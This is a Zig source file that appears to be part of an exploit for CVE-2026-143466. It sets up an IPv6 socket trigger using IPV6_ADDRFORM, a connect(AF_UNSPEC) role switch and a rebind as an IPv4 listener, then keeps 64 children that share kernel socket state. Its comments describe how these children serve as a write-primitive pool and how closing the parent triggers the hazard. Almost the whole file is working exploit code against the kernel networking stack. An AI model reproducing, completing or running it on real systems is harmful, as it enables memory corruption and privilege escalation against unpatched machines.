//! CVE-2026-143466 socket choreography (port of the reference make_trigger).
//!
//!   AF_INET6 listener (SO_REUSEADDR, V6ONLY=0, bind [::]:port, listen 4)
//!     -> IPv4-mapped client connect -> accept -> sfd
//!     -> close(listener)
//!     -> setsockopt(IPPROTO_IPV6, IPV6_ADDRFORM, PF_INET) on sfd
//!     -> connect(AF_UNSPEC)             (role switch; EAFNOSUPPORT/EINVAL ok)
//!     -> getsockname -> child_port -> bind 127.0.0.1:child_port -> listen 4
//!     -> 64 x (AF_INET client connect + accept) -> children[0..63]
//!     -> close(mapped client)
//!
//! Keeping 64 accepted children alive is what lets 300 triggers consume ~20k
//! fds; the remaining children of a hit trigger form the write-primitive pool.
//!
//! Error style: every fallible step returns an error union; owned fds are
//! released by `errdefer` on failure and by `closeAll()` on the caller's
//! failure path.  Absent fds are `null` optionals, not `-1` sentinels.

const std = @import("std");
const sys = @import("sys.zig");

pub const NCH: usize = 64;

pub const Trig = struct {
    parent: ?sys.fd_t = null,
    child: [NCH]?sys.fd_t = @splat(null),
};

/// Safe abort order: close the sharing children first while the parent's
/// pinet6 is still alive, then the parent itself.  Never close the parent
/// first (that is the hazard the exploit intentionally triggers later).
pub fn closeAll(t: *Trig) void {
    var k: usize = 0;
    while (k < NCH) : (k += 1) {
        if (t.child[k]) |fd| {
            sys.closeFd(fd);
            t.child[k] = null;
        }
    }
    if (t.parent) |fd| {
        sys.closeFd(fd);
        t.parent = null;
    }
}

pub fn makeTrigger(port: u16, out: *Trig) !void {
    out.* = .{};
    errdefer closeAll(out);

    var mapped: [16]u8 = @splat(0);
    mapped[10] = 0xff;
    mapped[11] = 0xff;
    mapped[12] = 127;
    mapped[13] = 0;
    mapped[14] = 0;
    mapped[15] = 1;

    const lfd = try sys.socket(sys.AF.INET6, sys.SOCK.STREAM | sys.SOCK.CLOEXEC, 0);
    var lfd_live = true;
    errdefer if (lfd_live) sys.closeFd(lfd);

    try sys.setsockoptInt(lfd, sys.SOL.SOCKET, sys.SO.REUSEADDR, 1);
    try sys.setsockoptInt(lfd, sys.IPPROTO.IPV6, sys.IPV6.V6ONLY, 0);

    var a6 = sys.sockaddrIn6(port, sys.in6_any, 0);
    try sys.bind(lfd, &a6);
    try sys.listen(lfd, 4);

    const cfd = try sys.socket(sys.AF.INET6, sys.SOCK.STREAM | sys.SOCK.CLOEXEC, 0);
    var cfd_live = true;
    errdefer if (cfd_live) sys.closeFd(cfd);

    a6 = sys.sockaddrIn6(port, mapped, 0);
    try sys.connect(cfd, &a6);

    const sfd = try sys.accept(lfd);
    var sfd_live = true;
    // On a failure after some children were accepted: close children before
    // the listener so the pinet6 is still referenced when they are torn down.
    errdefer if (sfd_live) {
        var ck: usize = 0;
        while (ck < NCH) : (ck += 1) {
            if (out.child[ck]) |fd| {
                sys.closeFd(fd);
                out.child[ck] = null;
            }
        }
        sys.closeFd(sfd);
    };
    sys.closeFd(lfd);
    lfd_live = false;

    // ---- IPV6_ADDRFORM: turn the tcp6_sock into PF_INET ----
    const family: i32 = sys.AF.INET;
    try sys.setsockopt(sfd, sys.IPPROTO.IPV6, sys.IPV6.ADDRFORM, &family);

    // ---- role switch: connect(AF_UNSPEC) ----
    var unspec = sys.sockaddrUnspec();
    sys.connect(sfd, &unspec) catch |e| switch (e) {
        error.AddressFamilyNotSupported, error.InvalidArgument => {},
        else => return e,
    };

    try sys.setsockoptInt(sfd, sys.SOL.SOCKET, sys.SO.REUSEADDR, 1);

    // ---- rebind on 127.0.0.1:<same port>, now as an IPv4 listener ----
    const sa = try sys.getsockname(sfd);
    if (sa.family != sys.AF.INET) return error.NotIPv4;
    const raw = std.mem.readInt(u16, sa.data[0..2], .little);
    const child_port = @byteSwap(raw);
    if (child_port == 0) return error.NoPort;

    var a4 = sys.sockaddrIn4(child_port, .{ 127, 0, 0, 1 });
    try sys.bind(sfd, &a4);
    try sys.listen(sfd, 4);

    var k: usize = 0;
    while (k < NCH) : (k += 1) {
        const wfd = try sys.socket(sys.AF.INET, sys.SOCK.STREAM | sys.SOCK.CLOEXEC, 0);
        var wfd_live = true;
        errdefer if (wfd_live) sys.closeFd(wfd);

        try sys.connect(wfd, &a4);
        const afd = try sys.accept(sfd);
        out.child[k] = afd;
        sys.closeFd(wfd);
        wfd_live = false;
    }

    sys.closeFd(cfd);
    cfd_live = false;
    out.parent = sfd;
    sfd_live = false;
}
